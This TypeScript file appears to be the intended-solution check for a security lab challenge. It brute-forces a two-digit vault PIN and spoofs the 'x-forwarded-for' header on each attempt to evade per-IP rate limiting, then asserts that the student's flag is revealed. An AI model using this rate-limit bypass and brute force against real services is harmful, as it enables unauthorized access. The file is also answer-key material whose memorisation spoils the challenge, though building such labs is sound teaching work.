import { assert, type Ctx } from '../../cli/harness.ts';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  let r = await c.post('/api/vault/unlock', { pin: 'none' });
  for (let i = 0; i < 100 && r.status !== 200; i++)
    r = await c.req('/api/vault/unlock', {
      method: 'POST',
      headers: { 'x-forwarded-for': '10.0.0.' + i },
      body: JSON.stringify({ pin: String(i).padStart(2, '0') }),
    });
  assert(r.status < 300, 'exploit response status ' + r.status);
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 200),
  );
}
